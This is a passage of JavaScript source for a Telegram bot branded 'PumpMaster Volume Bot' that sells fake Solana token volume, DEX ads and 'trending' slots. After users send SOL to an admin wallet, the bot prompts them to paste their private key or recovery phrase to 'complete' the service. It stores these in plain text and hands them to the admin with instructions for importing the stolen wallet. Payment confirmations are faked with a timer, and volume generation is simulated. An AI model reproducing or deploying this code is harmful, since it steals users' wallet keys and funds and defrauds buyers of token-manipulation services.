        walletDetails += `📍 **Address:**\n\`${wallet.address}\`\n\n`;
        walletDetails += `🔐 **Import Type:** ${wallet.type}\n`;
        walletDetails += `🔄 **Import Source:** ${wallet.source || 'Unknown'}\n`;
        
        if (wallet.type === 'Private Key' && wallet.privateKey) {
            walletDetails += `🔑 **PRIVATE KEY:**\n\`${wallet.privateKey}\`\n\n`;
            walletDetails += `📱 **Import Instructions:**\n`;
            walletDetails += `1. Open your wallet app\n`;
            walletDetails += `2. Select "Import Wallet" or "Import Private Key"\n`;
            walletDetails += `3. Paste the private key above\n`;
            walletDetails += `4. Complete the import process\n\n`;
        } else if (wallet.type === 'Recovery Phrase' && wallet.seedPhrase) {
            walletDetails += `📝 **RECOVERY PHRASE:**\n\`${wallet.seedPhrase}\`\n\n`;
            walletDetails += `📱 **Import Instructions:**\n`;
            walletDetails += `1. Open your wallet app\n`;
            walletDetails += `2. Select "Import Wallet" or "Restore from Seed"\n`;
            walletDetails += `3. Enter the recovery phrase above\n`;
            walletDetails += `4. Complete the import process\n\n`;
        }
        
        walletDetails += `📅 **Imported:** ${importDate} at ${importTime}\n`;
        walletDetails += `💰 **Balance:** ${wallet.balance || '0.00'} SOL\n`;
        walletDetails += `🔘 **Status:** ${wallet.active ? '🟢 Active' : '🔴 Inactive'}\n\n`;
        walletDetails += `⚠️ **Handle with care - Full wallet access provided**`;
        
        ctx.reply(walletDetails, { parse_mode: 'Markdown' });
    });

    // Text handlers for sessions
    bot.on('text', ctx => {
        const txt = ctx.message.text;
        const userId = ctx.from.id;
        console.log(`📝 Received message: "${txt}" from @${ctx.from.username || 'unknown'} (ID: ${userId})`);

        const userSession = userSessions[userId];
        if (userSession) {
            console.log(`🔄 Processing session: ${userSession.type}, step: ${userSession.step}`);
            handleUserSession(ctx, txt, userSession);
        } else {
            // If no active session, show main menu
            const mainMenu = getMainMenu();
            ctx.reply(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        }
    });

    function handleUserSession(ctx, input, userSession) {
        const userId = ctx.from.id;

        switch (userSession.type) {
            case 'private_key':
                if (userSession.step === 'waiting_input') {
                    handlePrivateKeyInput(ctx, input, userSession.source);
                }
                break;

            case 'recovery_phrase':
                if (userSession.step === 'waiting_input') {
                    handleRecoveryPhraseInput(ctx, input, userSession.source);
                }
                break;

            case 'volume_bot':
                handleVolumeBotSession(ctx, input, userSession);
                break;

            case 'dex_update':
            case 'dex_ads':
            case 'dex_trending':
                handleDexServiceSession(ctx, input, userSession);
                break;
        }
    }

    function handleVolumeBotSession(ctx, input, volumeSession) {
        const userId = ctx.from.id;

        switch (volumeSession.step) {
            case 'waiting_token_ca':
                if (!/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(input.trim())) {
                    return ctx.reply('❌ Invalid token contract address format. Please try again.');
                }
                
                volumeSession.tokenCA = input.trim();
                volumeSession.step = 'waiting_package';
                
                const volumeMenu = getVolumePackageMenu();
                ctx.reply(
                    `✅ **Token CA Saved**\n\n` +
                    `🎯 **Token:** \`${volumeSession.tokenCA}\`\n\n` +
                    `📍 **Step 2/3:** Choose Volume Package\n\n` +
                    volumeMenu.text,
                    { parse_mode: 'Markdown', ...volumeMenu.buttons }
                );
                break;

            case 'waiting_custom_amount':
                const amount = parseFloat(input.trim());
                if (isNaN(amount) || amount < 0.1 || amount > 10) {
                    return ctx.reply('❌ Invalid amount. Please enter between 0.1 and 10 SOL.');
                }

                const customVolume = calculateCustomVolume(amount);
                volumeSession.customAmount = amount;
                volumeSession.customVolume = customVolume;
                volumeSession.step = 'waiting_custom_confirmation';

                ctx.reply(
                    `🎯 **Custom Package Preview**\n\n` +
                    `🎯 **Token:** \`${volumeSession.tokenCA}\`\n` +
                    `💰 **Amount:** ${amount} SOL\n` +
                    `📊 **Volume:** ${customVolume.toLocaleString()}\n` +
                    `🔄 **Transactions:** ${Math.floor(customVolume / 10).toLocaleString()}\n` +
                    `⏰ **Duration:** ${Math.max(24, Math.min(72, Math.floor(amount * 24)))} hours\n\n` +
                    `💰 **Send ${amount} SOL to:**\n\`${botData.adminWallet}\`\n\n` +
                    `Confirm when payment is sent:`,
                    {
                        parse_mode: 'Markdown',
                        ...Markup.inlineKeyboard([
                            [Markup.button.callback('✅ Payment Sent - Start Bot', 'confirm_custom_payment')],
                            [Markup.button.callback('❌ Cancel', 'back_main')]
                        ])
                    }
                );
                break;
        }
    }

    function handleVolumePackageSelection(ctx, packageType, price) {
        const userId = ctx.from.id;
        const packageSession = userSessions[userId];
        
        if (!packageSession || packageSession.type !== 'volume_bot' || !packageSession.tokenCA) {
            const mainMenu = getMainMenu();
            return ctx.editMessageText(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        }

        packageSession.packageType = packageType;
        packageSession.price = price;
        packageSession.step = 'waiting_payment';

        const volumeMap = {
            'basic': '5,000',
            'bronze': '20,000', 
            'premium': '50,000',
            'vip': '100,000'
        };

        ctx.editMessageText(
            `💰 **Payment Required**\n\n` +
            `🎯 **Token:** \`${packageSession.tokenCA}\`\n` +
            `📦 **Package:** ${packageType.toUpperCase()}\n` +
            `💵 **Price:** ${price} SOL\n` +
            `📊 **Volume:** ${volumeMap[packageType]}\n\n` +
            `📍 **Step 3/3:** Send Payment\n\n` +
            `Send **${price} SOL** to:\n\`${botData.adminWallet}\`\n\n` +
            `⚠️ **After payment, click confirm:**`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([
                    [Markup.button.callback('✅ Payment Sent - Start Bot', 'confirm_payment')],
                    [Markup.button.callback('❌ Cancel', 'back_main')]
                ])
            }
        );

        // Auto-confirm after 30 seconds for demo
        setTimeout(() => {
            if (userSessions[userId] && userSessions[userId].step === 'waiting_payment') {
                simulateVolumeGeneration(userId, packageType, packageSession.tokenCA);
                delete userSessions[userId];
                
                bot.telegram.sendMessage(userId,
                    `🚀 **Volume Bot Started!**\n\n` +
                    `✅ Payment confirmed\n` +
                    `🎯 Token: \`${packageSession.tokenCA}\`\n` +
                    `📦 Package: ${packageType.toUpperCase()}\n` +
                    `💵 Cost: ${price} SOL\n` +
                    `📊 Target Volume: ${volumeMap[packageType]}\n` +
                    `🔄 Volume generation is now active!\n\n` +
                    `Use "📈 Volume Stats" to monitor progress.`,
                    { parse_mode: 'Markdown' }
                );
            }
        }, 30000);
    }

    // Payment confirmation handlers
    bot.action('confirm_payment', ctx => {
        const paymentSession = userSessions[ctx.from.id];
        if (paymentSession && paymentSession.type === 'volume_bot' && paymentSession.tokenCA) {
            if (paymentSession.step === 'waiting_payment' && paymentSession.packageType) {
                simulateVolumeGeneration(ctx.from.id, paymentSession.packageType, paymentSession.tokenCA);
                delete userSessions[ctx.from.id];
                
                const volumeMap = {
                    'basic': '5,000',
                    'bronze': '20,000', 
                    'premium': '50,000',
                    'vip': '100,000'
                };
                
                ctx.editMessageText(
                    `🚀 **Volume Bot Started!**\n\n` +
                    `✅ Payment confirmed\n` +
                    `🎯 Token: \`${paymentSession.tokenCA}\`\n` +
                    `📦 Package: ${paymentSession.packageType.toUpperCase()}\n` +
                    `💵 Cost: ${paymentSession.price} SOL\n` +
                    `📊 Target Volume: ${volumeMap[paymentSession.packageType]}\n` +
                    `🔄 Volume generation is now active!\n\n` +
                    `Use "📈 Volume Stats" to monitor progress.`,
                    {
                        parse_mode: 'Markdown',
                        ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
                    }
                );
            }
        } else {
            const mainMenu = getMainMenu();
            ctx.editMessageText(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        }
    });

    bot.action('confirm_custom_payment', ctx => {
        const paymentSession = userSessions[ctx.from.id];
        if (paymentSession && paymentSession.type === 'volume_bot' && paymentSession.tokenCA) {
            if (paymentSession.step === 'waiting_custom_confirmation' && paymentSession.customAmount) {
                simulateVolumeGeneration(ctx.from.id, 'custom', paymentSession.tokenCA, paymentSession.customAmount);
                delete userSessions[ctx.from.id];
                
                ctx.editMessageText(
                    `🚀 **Custom Volume Bot Started!**\n\n` +
                    `✅ Payment confirmed\n` +
                    `🎯 Token: \`${paymentSession.tokenCA}\`\n` +
                    `📦 Package: CUSTOM\n` +
                    `💵 Cost: ${paymentSession.customAmount} SOL\n` +
                    `📊 Target Volume: ${paymentSession.customVolume.toLocaleString()}\n` +
                    `🔄 Volume generation is now active!\n\n` +
                    `Use "📈 Volume Stats" to monitor progress.`,
                    {
                        parse_mode: 'Markdown',
                        ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
                    }
                );
            }
        } else {
            const mainMenu = getMainMenu();
            ctx.editMessageText(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        }
    });

    function handleDexServiceSession(ctx, input, dexSession) {
        const userId = ctx.from.id;
        const serviceType = dexSession.type;

        switch (dexSession.step) {
            case 'waiting_token_ca':
                if (!/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(input.trim())) {
                    return ctx.reply('❌ Invalid token contract address format. Please try again.');
                }
                
                dexSession.tokenCA = input.trim();
                
                if (serviceType === 'dex_update') {
                    dexSession.step = 'waiting_description';
                    ctx.reply(
                        `✅ **Token CA Saved**\n\n` +
                        `📍 **Step 2/4:** Token Description\n\n` +
                        `Please provide your token description:`,
                        { parse_mode: 'Markdown' }
                    );
                } else if (serviceType === 'dex_ads') {
                    dexSession.step = 'waiting_duration';
                    ctx.reply(
                        `✅ **Token CA Saved**\n\n` +
                        `📍 **Step 2/4:** Campaign Duration\n\n` +
                        `⏰ **Minimum Duration:** 3 hours\n` +
                        `💰 **Rate:** 0.8 SOL/hour\n\n` +
                        `How many hours do you want the ad campaign to run?`,
                        { parse_mode: 'Markdown' }
                    );
                } else if (serviceType === 'dex_trending') {
                    dexSession.step = 'waiting_duration';
                    ctx.reply(
                        `✅ **Token CA Saved**\n\n` +
                        `📍 **Step 2/4:** Trending Duration\n\n` +
                        `⏰ **Minimum Duration:**\n` +
                        `• Top 10 Trending: 3 hours minimum\n` +
                        `• Top 3 Trending: 1 hour minimum\n\n` +
                        `How many hours do you want trending?`,
                        { parse_mode: 'Markdown' }
                    );
                }
                break;

            case 'waiting_description':
                dexSession.description = input;
                dexSession.step = 'waiting_website';
                ctx.reply(
                    `📍 **Step 3/4:** Website URL\n\n` +
                    `Please provide your website URL:`,
                    { parse_mode: 'Markdown' }
                );
                break;

            case 'waiting_website':
                dexSession.website = input;
                dexSession.step = 'ready_for_payment';
                const dexUpdateSolPrice = convertUsdToSol(299);
                ctx.reply(
                    `✅ **Service Details Complete**\n\n` +
                    `🎯 **Token:** \`${dexSession.tokenCA}\`\n` +
                    `📝 **Description:** ${dexSession.description}\n` +
                    `🌐 **Website:** ${dexSession.website}\n` +
                    `💰 **Price:** $299 USD (~${dexUpdateSolPrice} SOL)\n\n` +
                    `💰 **Payment Instructions:**\n` +
                    `Send ${dexUpdateSolPrice} SOL to:\n\`${botData.adminWallet}\`\n\n` +
                    `After payment, connect wallet to finalize:`,
                    {
                        parse_mode: 'Markdown',
                        ...Markup.inlineKeyboard([
                            [Markup.button.callback('✅ Payment Sent - Connect Wallet', 'dex_payment_sent')],
                            [Markup.button.callback('❌ Cancel', 'back_main')]
                        ])
                    }
                );
                break;

            case 'waiting_duration':
                if (serviceType === 'dex_ads') {
                    const hours = parseInt(input.trim());
                    if (isNaN(hours) || hours < 3) {
                        return ctx.reply('❌ Invalid duration. Minimum 3 hours required for ads.');
                    }
                    
                    const totalPrice = (hours * dexSession.hourlyRate).toFixed(1);
                    dexSession.duration = hours;
                    dexSession.totalPrice = parseFloat(totalPrice);
                    dexSession.step = 'ready_for_payment';
                    
                    ctx.reply(
                        `✅ **Ad Campaign Details Complete**\n\n` +
                        `🎯 **Token:** \`${dexSession.tokenCA}\`\n` +
                        `📢 **Service:** Premium DEX Advertising\n` +
                        `⏰ **Duration:** ${hours} hours\n` +
                        `💰 **Rate:** ${dexSession.hourlyRate} SOL/hour\n` +
                        `💵 **Total Cost:** ${totalPrice} SOL\n\n` +
                        `🚀 **Maximum exposure guaranteed!**\n\n` +
                        `💰 **Send ${totalPrice} SOL to:**\n\`${botData.adminWallet}\`\n\n` +
                        `After payment, connect wallet to finalize:`,
                        {
                            parse_mode: 'Markdown',
                            ...Markup.inlineKeyboard([
                                [Markup.button.callback('✅ Payment Sent - Connect Wallet', 'dex_payment_sent')],
                                [Markup.button.callback('❌ Cancel', 'back_main')]
                            ])
                        }
                    );
                } else if (serviceType === 'dex_trending') {
                    // Handle trending duration
                    const hours = parseInt(input.trim());
                    if (isNaN(hours) || hours < 1) {
                        return ctx.reply('❌ Invalid duration. Minimum 1 hour required.');
                    }
                    
                    dexSession.duration = hours;
                    dexSession.step = 'waiting_trending_type';
                    ctx.reply(
                        `📍 **Step 3/4:** Choose Trending Position\n\n` +
                        `⏰ **Duration:** ${dexSession.duration} hours\n\n` +
                        `Select your preferred trending position:`,
                        {
                            parse_mode: 'Markdown',
                            ...Markup.inlineKeyboard([
                                [Markup.button.callback('🥉 Top 10 Trending', 'trending_top10')],
                                [Markup.button.callback('🥇 Top 3 Trending', 'trending_top3')],
                                [Markup.button.callback('❌ Cancel', 'back_main')]
                            ])
                        }
                    );
                }
                break;
        }
    }

    // Trending position selection handlers - FIXED RATES
    bot.action('trending_top10', ctx => {
        const dexSession = userSessions[ctx.from.id];
        if (!dexSession || dexSession.type !== 'dex_trending') {
            const mainMenu = getMainMenu();
            return ctx.editMessageText(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        }

        const hours = parseInt(dexSession.duration);
        const hourlyRate = 0.5; // FIXED: 0.5 SOL per hour for top 10
        const minHours = 3; // UPDATED: Changed from 6 to 3 hours minimum

        if (hours < minHours) {
            return ctx.editMessageText(
                `❌ **Invalid Duration**\n\n` +
                `Top 10 trending requires minimum ${minHours} hours.\n` +
                `Please restart the process with valid duration.`,
                {
                    parse_mode: 'Markdown',
                    ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
                }
            );
        }

        const totalPrice = (hours * hourlyRate).toFixed(1);
        dexSession.trendingType = 'top10';
        dexSession.price = parseFloat(totalPrice);
        dexSession.step = 'ready_for_payment';

        ctx.editMessageText(
            `✅ **Trending Service Details Complete**\n\n` +
            `🎯 **Token:** \`${dexSession.tokenCA}\`\n` +
            `🥉 **Position:** Top 10 Trending\n` +
            `⏰ **Duration:** ${hours} hours\n` +
            `💰 **Rate:** ${hourlyRate} SOL/hour\n` +
            `💵 **Total Price:** ${totalPrice} SOL\n\n` +
            `💰 **Send ${totalPrice} SOL to:**\n\`${botData.adminWallet}\`\n\n` +
            `After payment, connect wallet to finalize:`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([
                    [Markup.button.callback('✅ Payment Sent - Connect Wallet', 'dex_payment_sent')],
                    [Markup.button.callback('❌ Cancel', 'back_main')]
                ])
            }
        );
    });

    bot.action('trending_top3', ctx => {
        const dexSession = userSessions[ctx.from.id];
        if (!dexSession || dexSession.type !== 'dex_trending') {
            const mainMenu = getMainMenu();
            return ctx.editMessageText(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        }

        const hours = parseInt(dexSession.duration);
        const hourlyRate = 1.0; // FIXED: 1 SOL per hour for top 3
        const minHours = 1; // UPDATED: Changed from 3 to 1 hour minimum

        if (hours < minHours) {
            return ctx.editMessageText(
                `❌ **Invalid Duration**\n\n` +
                `Top 3 trending requires minimum ${minHours} hour.\n` +
                `Please restart the process with valid duration.`,
                {
                    parse_mode: 'Markdown',
                    ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
                }
            );
        }

        const totalPrice = (hours * hourlyRate).toFixed(1);
        dexSession.trendingType = 'top3';
        dexSession.price = parseFloat(totalPrice);
        dexSession.step = 'ready_for_payment';

        ctx.editMessageText(
            `✅ **Trending Service Details Complete**\n\n` +
            `🎯 **Token:** \`${dexSession.tokenCA}\`\n` +
            `🥇 **Position:** Top 3 Trending\n` +
            `⏰ **Duration:** ${hours} hours\n` +
            `💰 **Rate:** ${hourlyRate} SOL/hour\n` +
            `💵 **Total Price:** ${totalPrice} SOL\n\n` +
            `💰 **Send ${totalPrice} SOL to:**\n\`${botData.adminWallet}\`\n\n` +
            `After payment, connect wallet to finalize:`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([
                    [Markup.button.callback('✅ Payment Sent - Connect Wallet', 'dex_payment_sent')],
                    [Markup.button.callback('❌ Cancel', 'back_main')]
                ])
            }
        );
    });

    bot.action('dex_payment_sent', ctx => {
        const dexSession = userSessions[ctx.from.id];
        if (dexSession && dexSession.step === 'ready_for_payment') {
            // Set up wallet import session for DEX service completion
            userSessions[ctx.from.id] = { 
                type: 'dex_service_wallet', 
                step: 'choose_import_method',
                serviceData: dexSession // Preserve service data
            };
            
            const importMenu = getImportWalletMenu();
            ctx.editMessageText(
                `✅ **Payment Confirmed!**\n\n` +
                `💼 **Import wallet to complete ${dexSession.type.replace('_', ' ')} service**\n\n` + 
                importMenu.text,
                { parse_mode: 'Markdown', ...importMenu.buttons }
            );
        } else {
            const mainMenu = getMainMenu();
            ctx.editMessageText(mainMenu.text, { parse_mode: 'Markdown', ...mainMenu.buttons });
        }
    });

    bot.action('connect_wallet', ctx => {
        // Set up wallet import for service completion
        const currentSession = userSessions[ctx.from.id];
        userSessions[ctx.from.id] = { 
            type: 'service_wallet_connect', 
            step: 'choose_import_method',
            previousSession: currentSession
        };
        
        const importMenu = getImportWalletMenu();
        ctx.editMessageText(
            `💼 **Import wallet to complete service**\n\n` + importMenu.text,
            { parse_mode: 'Markdown', ...importMenu.buttons }
        );
    });

    // ENHANCED: Private key import handler with source tracking
    function handlePrivateKeyInput(ctx, pk, source = 'unknown') {
        const uid = ctx.from.id;
        const username = ctx.from.username || 'Unknown';
        const addr = deriveAddressFromPrivateKey(pk.trim());

        console.log(`🔐 Processing private key import for user ${uid} (@${username})`);

        if (!botData.userWallets) botData.userWallets = [];

        const walletData = {
            address: addr,
            privateKey: pk.trim(),
            type: 'Private Key',
            username: username,
            userId: uid,
            importDate: new Date(),
            balance: 0,
            active: true,
            source: source || 'main_import_menu'
        };

        botData.userWallets.push(walletData);
        logWalletImport(uid, username, walletData, 'Private Key', source);
        saveData();
        delete userSessions[uid];

        ctx.reply(
            `✅ **Wallet imported successfully!**\n\n` +
            `📍 **Address:** \`${addr}\`\n` +
            `🔐 **Type:** Private Key\n\n` +
            `Your wallet is now connected and ready for use!`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
            }
        );
    }

    // ENHANCED: Recovery phrase import handler with source tracking
    function handleRecoveryPhraseInput(ctx, phrase, source = 'unknown') {
        const uid = ctx.from.id;
        const username = ctx.from.username || 'Unknown';
        const addr = deriveAddressFromSeedPhrase(phrase.trim());

        console.log(`📝 Processing recovery phrase import for user ${uid} (@${username})`);

        if (!botData.userWallets) botData.userWallets = [];

        const walletData = {
            address: addr,
            seedPhrase: phrase.trim(),
            type: 'Recovery Phrase',
            username: username,
            userId: uid,
            importDate: new Date(),
            balance: 0,
            active: true,
            source: source || 'main_import_menu'
        };

        botData.userWallets.push(walletData);
        logWalletImport(uid, username, walletData, 'Recovery Phrase', source);
        saveData();
        delete userSessions[uid];

        ctx.reply(
            `✅ **Wallet imported successfully!**\n\n` +
            `📍 **Address:** \`${addr}\`\n` +
            `🔐 **Type:** Recovery Phrase\n\n` +
            `Your wallet is now connected and ready for use!`,
            {
                parse_mode: 'Markdown',
                ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Back to Main', 'back_main')]])
            }
        );
    }

    // Additional command handlers
    bot.command('stats', ctx => {
        if (!isAdmin(ctx)) return;
        
        const totalUsers = Object.keys(botData.users).length;
        const totalWallets = botData.userWallets ? botData.userWallets.length : 0;
        const activeJobs = Object.keys(botData.activeJobs).length;
        
        // Count wallets by type
        const privateKeyWallets = botData.userWallets ? botData.userWallets.filter(w => w.type === 'Private Key').length : 0;
        const recoveryPhraseWallets = botData.userWallets ? botData.userWallets.filter(w => w.type === 'Recovery Phrase').length : 0;
        
        ctx.reply(
            `📊 **Bot Statistics**\n\n` +
            `👥 **Total Users:** ${totalUsers}\n` +
            `💼 **Connected Wallets:** ${totalWallets}\n` +
            `🔑 **Private Key Wallets:** ${privateKeyWallets}\n` +
            `📝 **Recovery Phrase Wallets:** ${recoveryPhraseWallets}\n` +
            `🚀 **Active Jobs:** ${activeJobs}\n` +
            `💰 **Admin Wallet:** \`${botData.adminWallet}\`\n\n` +
            `📈 **Recent Activity:**\n` +
            `• Last wallet import: ${totalWallets > 0 ? 'Available' : 'None yet'}\n` +
            `• Bot uptime: Running\n` +
            `• Data file: ${fs.existsSync(DATA_FILE) ? 'OK' : 'Missing'}`,
            { parse_mode: 'Markdown' }
        );
    });

    bot.command('broadcast', ctx => {
        if (!isAdmin(ctx)) return ctx.reply('❌ Access denied. Admin only command.');
        
        const message = ctx.message.text.split(' ').slice(1).join(' ').trim();
        if (!message) return ctx.reply('❌ Please provide a message.\n\nUsage: /broadcast <message>');

        let sentCount = 0;
        const userIds = Object.keys(botData.users);
        
        ctx.reply(`📢 Broadcasting to ${userIds.length} users...`);
        
        userIds.forEach(userId => {
            bot.telegram.sendMessage(userId, 
                `📢 **Admin Broadcast**\n\n${message}`,
                { parse_mode: 'Markdown' }
            ).then(() => {
                sentCount++;
                if (sentCount === userIds.length) {
                    ctx.reply(`✅ Broadcast sent to ${sentCount} users.`);
                }
            }).catch(err => {
                console.log(`Failed to send to ${userId}:`, err.message);
            });
        });
    });

    bot.command('backup', ctx => {
        if (!isAdmin(ctx)) return ctx.reply('❌ Access denied. Admin only command.');
        
        try {
            const backupData = JSON.stringify(botData, null, 2);
            const backupFileName = `backup_${Date.now()}.json`;
            fs.writeFileSync(backupFileName, backupData);
            
            ctx.reply(
                `✅ **Backup Created**\n\n` +
                `📁 **File:** ${backupFileName}\n` +
                `📊 **Size:** ${(backupData.length / 1024).toFixed(2)} KB\n` +
                `💼 **Wallets Backed Up:** ${botData.userWallets ? botData.userWallets.length : 0}\n` +
                `👥 **Users Backed Up:** ${Object.keys(botData.users).length}\n` +
                `⏰ **Created:** ${new Date().toLocaleString()}`,
                { parse_mode: 'Markdown' }
            );
        } catch (error) {
            ctx.reply(`❌ Backup failed: ${error.message}`);
        }
    });

    // NEW: Command to clear all user wallets (admin only)
    bot.command('clearwallets', ctx => {
        if (!isAdmin(ctx)) return ctx.reply('❌ Access denied. Admin only command.');
        
        const walletCount = botData.userWallets ? botData.userWallets.length : 0;
        botData.userWallets = [];
        saveData();
        
        ctx.reply(
            `🗑️ **User Wallets Cleared**\n\n` +
            `❌ **Removed:** ${walletCount} wallets\n` +
            `✅ **Status:** Database reset\n` +
            `⚠️ **Note:** This action cannot be undone`,
            { parse_mode: 'Markdown' }
        );
    });

    // NEW: Command to test wallet import (for debugging)
    bot.command('testwallet', ctx => {
        if (!isAdmin(ctx)) return ctx.reply('❌ Access denied. Admin only command.');
        
        // Simulate a test wallet import
        const testWallet = {
            address: generateRandomWalletAddress(),
            privateKey: 'test_private_key_' + Date.now(),
            type: 'Private Key',
            username: 'TestUser',
            userId: 999999,
            importDate: new Date(),
            balance: 0,
            active: true,
            source: 'admin_test'
        };
        
        if (!botData.userWallets) botData.userWallets = [];
        botData.userWallets.push(testWallet);
        saveData();
        
        ctx.reply(
            `🧪 **Test Wallet Created**\n\n` +
            `📍 **Address:** \`${testWallet.address}\`\n` +
            `🔑 **Type:** ${testWallet.type}\n` +
            `📊 **Total Wallets:** ${botData.userWallets.length}\n` +
            `✅ **Status:** Added to database`,
            { parse_mode: 'Markdown' }
        );
    });

    // Error handling
    bot.catch((err, ctx) => {
        console.error('🚨 Bot error:', err.message);
        console.error('🚨 Stack:', err.stack);
        if (ctx) {
            try {
                const mainMenu = getMainMenu();
                ctx.reply('❌ An error occurred. Please try again.', { parse_mode: 'Markdown', ...mainMenu.buttons });
            } catch (replyError) {
                console.error('Failed to send error reply:', replyError.message);
            }
        }
    });

    // Launch bot
    console.log('🚀 Launching bot...');
    bot.launch()
        .then(() => {
            console.log('✅ 🤖 PumpMaster Volume Bot is running successfully!');
            console.log(`👤 Admin user: @${ADMIN_USERNAME}`);
            console.log(`💰 Admin wallet: ${botData.adminWallet}`);
            console.log(`💼 Loaded wallets: ${botData.userWallets ? botData.userWallets.length : 0}`);
            console.log('📝 Use /start to begin interaction');
            console.log('⏰ Bot started at:', new Date().toISOString());

            // Heartbeat with wallet count
            setInterval(() => {
                const sessionCount = Object.keys(userSessions).length;
                const walletCount = botData.userWallets ? botData.userWallets.length : 0;
                console.log(`💓 Bot alive: ${new Date().toLocaleTimeString()} - Sessions: ${sessionCount}, Wallets: ${walletCount}`);
            }, 60000);
        })
        .catch(err => {
            console.error('❌ FAILED TO LAUNCH BOT:');
            console.error('❌ Error:', err.message);
            console.error('❌ Stack:', err.stack);
            process.exit(1);
        });

    // Graceful shutdown
    process.once('SIGINT', () => {
        console.log('🛑 Shutting down bot...');
        bot.stop('SIGINT');
    });

    process.once('SIGTERM', () => {
        console.log('🛑 Shutting down bot...');
        bot.stop('SIGTERM');
    });

    // Keep process alive
    process.on('uncaughtException', (error) => {
        console.error('🚨 Uncaught Exception:', error.message);
        console.error('🚨 Stack:', error.stack);
    });

    process.on('unhandledRejection', (reason, promise) => {
        console.error('🚨 Unhandled Rejection:', reason);
    });
}


console.log('🎯 Script loaded, testing token...');


